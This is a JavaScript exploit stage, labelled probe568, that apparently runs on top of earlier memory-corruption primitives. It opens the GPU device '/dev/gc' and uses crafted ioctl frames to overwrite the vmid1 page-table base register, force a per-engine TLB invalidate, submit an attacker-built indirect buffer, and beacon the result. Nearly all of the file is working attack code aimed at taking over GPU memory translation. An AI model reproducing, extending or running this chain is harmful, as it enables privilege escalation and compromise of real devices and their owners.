// probe568 — vmid1 clone + the per-engine VM_INVALIDATE_ENG0_REQ (0x28a3).
//
// probe564 used the global VM_L2_CNTL2 invalidate (0x2841=3) and the IB still
// faulted.  The Linux driver flushes after a PT-base change with
// VM_INVALIDATE_ENG0_REQ = PER_VMID|FLUSH_TYPE|L2_PTES|L2_PDE0/1/2|L1_PTES,
// then polls VM_INVALIDATE_ENG0_ACK (0x28b5) for the vmid bit.  This probe does
// exactly that for vmid1 (bit 1), then submits the IB.
//
// R0 open | R1-R6 place IB at 0xf800145000 (reads scratch 0xf800146000)
// R7/R8  copy 0x64de0005 -> 0x28ed (vmid1 PT base)
// R9/R10 write 0x7c0002 -> 0x28a3 (engine0 invalidate, vmid1)
// R11 sleep 10ms | R12/R13 read 0x28b5 ACK
// R14 submit | R15 sleep 50ms | R16 READ | R17 verdict
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133, SUBMIT = 0xc0108102;
const IB_LO = 0x00145000, IB_HI = 0x000000f8;
const SCR_LO = 0x00146000, SCR_HI = 0x000000f8;
const IB = [0xc0044000, 0x00100002, SCR_LO, SCR_HI, 0x0000226e, 0x00000000];
const INV_REQ = 0x007c0002; // vmid1 | L2 PTEs/PDE0/1/2 | L1 PTEs
globalThis.POC_ROUNDS = 18;

let P = 0, F = 0, C = 0, ro = 0, ts1 = 0, ts2 = 0, fd = -1, submitBuf = 0, ibRec = 0;
let val = -1, ack = -1, subRet = -2, subErr = -9;

function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function wrframe(value, lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00000200);
  write32(F + 0x0c, lo); write32(F + 0x10, hi); write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copyreg(lo, hi, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo); write32(F + 0x14, hi); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function copyrr(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16); ts1 = malloc(16); ts2 = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  write64(ts1, 0n); write64(ts1 + 8, 10000000n);
  write64(ts2, 0n); write64(ts2 + 8, 50000000n);
  submitBuf = malloc(0x10); write32(submitBuf + 0, 0); write32(submitBuf + 4, 1);
  ibRec = malloc(0x10);
  write32(ibRec + 0, 0xc0023f00); write32(ibRec + 4, IB_LO); write32(ibRec + 8, IB_HI); write32(ibRec + 12, 6);
  write64(submitBuf + 8, BigInt(ibRec));
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const SL = (ts, tag) => ({ rax: 240, address: t.syscall_wrapper, args: [ts, 0], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 6) { const i = R - 1; wrframe(IB[i], IB_LO + i * 4, IB_HI); return [FR('w' + i), RD('q' + i), CL('x' + i), ER]; }
  if (R === 7) { wrframe(0x64de0005, SCR_LO, SCR_HI); return [FR('v1'), RD('q7'), CL('y7'), ER]; }
  if (R === 8) { copyreg(SCR_LO, SCR_HI, 0x28ed); return [FR('pt'), RD('q8'), CL('z8'), ER]; }
  if (R === 9) { wrframe(INV_REQ, SCR_LO, SCR_HI); return [FR('v2'), RD('q9'), CL('y9'), ER]; }
  if (R === 10) { copyreg(SCR_LO, SCR_HI, 0x28a3); return [FR('inv'), RD('q10'), CL('z10'), ER]; }
  if (R === 11) return [SL(ts1, 'sl1'), ER];
  if (R === 12) { copyrr(0x28b5, 0x226e); return [FR('ack'), RD('q12'), CL('z12'), ER]; }
  if (R === 13) return [RD('r13'), ER];
  if (R === 14) return [{ rax: 54, address: t.syscall_wrapper, args: [fd, SUBMIT, submitBuf], tag: 'sub' }, ER];
  if (R === 15) return [SL(ts2, 'sl2'), ER];
  if (R === 16) return [RD('rp'), ER];
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 13) { ack = oracle() >>> 0; beacon('P568A', `ack=0x${(ack >>> 0).toString(16)}`); return false; }
  if (R === 14) {
    subRet = n(v[1]);
    try { const ep = BigInt.asIntN(64, v[2]); if (ep > 0n) subErr = read_uint32(read_memory(Number(ep), 4, 'P568E'), 0); } catch (e) {}
    return false;
  }
  if (R === 16) {
    val = oracle() >>> 0;
    beacon('VERDICT', `P568|ack=0x${(ack >>> 0).toString(16)}|post=0x${(val >>> 0).toString(16)}` +
      `|sub=${subRet}/e${subErr}|exec=${val === 3 ? 1 : 0}`);
    flush_beacons();
    return true;
  }
  return false;
}
function poc_finish() {}
